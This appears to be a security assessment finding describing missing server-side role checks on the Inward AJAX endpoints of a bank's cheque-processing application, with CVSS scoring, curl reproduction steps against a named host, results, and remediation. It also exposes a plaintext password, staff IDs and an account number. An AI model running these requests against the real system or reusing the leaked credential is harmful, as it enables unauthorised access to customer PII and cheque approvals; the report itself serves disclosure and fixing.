# CAND-06 — Systemic BFLA: Inward AJAX Layer Wide Open to All Roles

## Summary
**CVSS 3.1: 9.1 (Critical)** — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`
- Attack vector: Network (authenticated API)
- Attack complexity: Low
- Privileges required: Low (any authenticated role)
- User interaction: None
- Scope: Unchanged
- Confidentiality: High (full cheque PII: accounts, payees, phones, emails, amounts)
- Integrity: High (cross-role Submit, UpdateCorrection reachable)
- Availability: None

---

## Summary
**Every non-admin role (Maker, Checker, Report) can invoke ALL Inward AJAX endpoints** — including both Maker and Checker queue searches, Submit actions, account lookups, and Finacle history. The page-level nav-stamp enforces roles on the UI, but **every AJAX action endpoint lacks server-side role checks**. This is a **class break** of the maker-checker separation the application is built on.

---

## Affected Endpoints (All Roles → All Endpoints)

| Endpoint | Maker | Checker | Report | Data Exposed |
|----------|-------|---------|--------|--------------|
| `SearchTechnical` (Maker queue) | ✅ | ✅ | ✅ | Full cheque PII (account, payee, phone, email, amount) |
| `SearchTechnicalChecker` (Checker queue) | ✅ | ✅ | ✅ | Checker queue structure + data |
| `Submit` (Pass/Refer/Correction) | ✅ | ✅ | ✅ | Controller logic reached (500) |
| `GetAccountDetails` | ✅ | ✅ | ✅ | Masked customer names (PII) |
| `GetApplicableCycle` | ✅ | ✅ | ✅ | Cycle configuration |
| `GetRetriggerHistory` | ✅ | ✅ | ✅ | Finacle retrigger operational data |

---

## Steps to Reproduce

**Step 1 — Login as any non-admin role (Maker C57708, Checker C57492, Report C54369):**
```bash
# Login as any role
python3 cp_login.py C54369 "ModiModi@007"
```

**Step 2 — Get dashboard token and stamp target page:**
```bash
# Get dashboard token
curl -k -X GET "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/Dashboard" \
  -b cookies.txt

# Stamp TechnicalVerification page (required for nav-stamp flow)
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SetNavigationStamp" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "menuUrl=~/Inward/Inward/TechnicalVerification"
```

**Step 3 — Call ANY Inward AJAX endpoint:**
```bash
# Maker queue
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/SearchTechnical" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "ClearingDate=2026-12-04&__Invariant=ClearingDate&ClearingType=14&AmountRangeId=1&Cycle=C3"

# Checker queue
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/SearchTechnicalChecker" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "ClearingDate=2026-12-04&__Invariant=ClearingDate&ClearingType=14&AmountRangeId=1&Cycle=C3"

# Submit (Pass/Refer/Correction)
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/Submit" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "ActionType=Pass&SelectedCheque.ITEM_ID=24163"

# GetAccountDetails
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Inward/Inward/GetAccountDetails" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "accountNo=309001485046"
```

---

## Expected Results (All Roles)

| Endpoint | Maker | Checker | Report |
|----------|-------|---------|--------|
| `SearchTechnical` | 200 OK, 536KB, PII | 200 OK, 544KB, PII | 200 OK, 424KB, PII |
| `SearchTechnicalChecker` | 200 OK, 83KB | 200 OK, 94KB | 200 OK, 53KB |
| `Submit` (invalid ITEM_ID) | 500 (controller logic) | 500 | 500 |
| `GetAccountDetails` | 200 OK, masked names | 200 OK, masked names | 200 OK, masked names |

### Deterministic Oracle (A/B/C across 3 roles)
- **Same endpoint + same params + different roles = identical data access**
- **Maker reads Checker queue** (`SearchTechnicalChecker` returns 83KB)
- **Checker reads Maker queue** (`SearchTechnical` returns 544KB)
- **Report reads BOTH queues** despite having NO queue UI links

---

## Proof of Impact
- **Maker-checker separation BROKEN at API layer** — dual control exists only in UI
- **Cross-role PII leak** — account numbers, payees, phones, emails, amounts
- **Finacle operational data leak** to Report role (no UI access)
- **Foundation for CAND-07, CAND-10, CAND-15** — Submit, UpdateCorrection, Self-Approval all reachable

---

## Root Cause
Page-level nav-stamp (`SetNavigationStamp`) enforces roles on **UI navigation only**. The underlying AJAX endpoints (`/Inward/Inward/*`) have **zero server-side role checks**.

---

## Remediation
1. Add role/policy authorization to every `/Inward/Inward/*` action method
2. Implement resource-based authorization (e.g., `CanAccessMakerQueue`, `CanAccessCheckerQueue`)
3. Validate caller role matches queue ownership before returning data
2. Add audit logging for cross-role access attempts

---

## References
- Validation record: `state/validations/CAND-06.json`
- Related: CAND-07 (Submit BFLA), CAND-08 (GetAccountDetails BFLA), CAND-09 (IDOR), CAND-10 (UpdateCorrection BFLA), CAND-15 (Self-Approval)
- Evidence: `recon/cross_maker.txt`, `cross_checker.txt`, `cross_report.txt`, `submit_authz_*.txt`, `acct_maker.txt`, `acct_report.txt`, `cp_cross_role_search.py`, `cp_submit_authz.py`